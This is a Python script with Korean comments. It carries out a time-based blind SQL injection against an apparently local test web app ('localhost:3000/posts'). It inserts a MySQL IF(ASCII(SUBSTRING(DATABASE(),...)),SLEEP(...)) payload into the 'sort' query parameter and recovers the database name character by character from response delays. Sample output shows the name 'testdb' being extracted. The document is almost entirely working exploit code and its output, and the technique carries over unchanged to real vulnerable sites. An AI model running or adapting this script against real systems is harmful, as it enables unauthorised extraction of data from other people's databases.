import requests, time

BASE_URL = "http://localhost:3000/posts"
SLEEP = 2.0     # 참일 때 지연
TIMEOUT = 10
MAXLEN = 64
ASCII_MIN, ASCII_MAX = 32, 126      # 가시문자 범위

def rt(params):
    t0 = time.perf_counter()    # 프로그램 시작부터 경과된 시간을 부동 소수점 초 단위로 반환
    r = requests.get(BASE_URL, params=params, timeout=TIMEOUT)
    r.raise_for_status()    # 응답 객체(Response object)의 상태 코드를 확인하여 예외를 발생시키는 메서드
    return time.perf_counter() - t0

def baseline():
    return rt({"sort": "id", "dir": "DESC"})

def is_true(pos, code, base):
    # ASCII(SUBSTRING(DATABASE(),pos,1)) = code ?
    # => (SELECT IF(ASCII(SUBSTRING(DATABASE(),1,1))=84,SLEEP(3),1))
    payload = f"(SELECT IF(ASCII(SUBSTRING(DATABASE(),{pos},1))={code}, SLEEP({SLEEP}),1))"
    t = rt({"sort": payload, "dir": "DESC"})
    return t > base + SLEEP * 0.6

def extract_dbname():
    base = baseline()
    name = ""
    for pos in range(1, MAXLEN + 1):
        found = False
        for code in range(ASCII_MIN, ASCII_MAX + 1):
            if is_true(pos, code, base):
                name += chr(code)
                print(f"[+] pos {pos}: {chr(code)}  =>  {name}")
                found = True
                break
        if not found:  # 더 이상 글자 없음
            break
    return name

if __name__ == "__main__":
    print("[*] extracting DATABASE() ...")
    db = extract_dbname()
    print(f"\n[+] DATABASE() = {db!r}")


# [*] extracting DATABASE() ...
# [+] pos 1: t  =>  t
# [+] pos 2: e  =>  te
# [+] pos 3: s  =>  tes
# [+] pos 4: t  =>  test
# [+] pos 5: d  =>  testd
# [+] pos 6: b  =>  testdb

# [+] DATABASE() = 'testdb'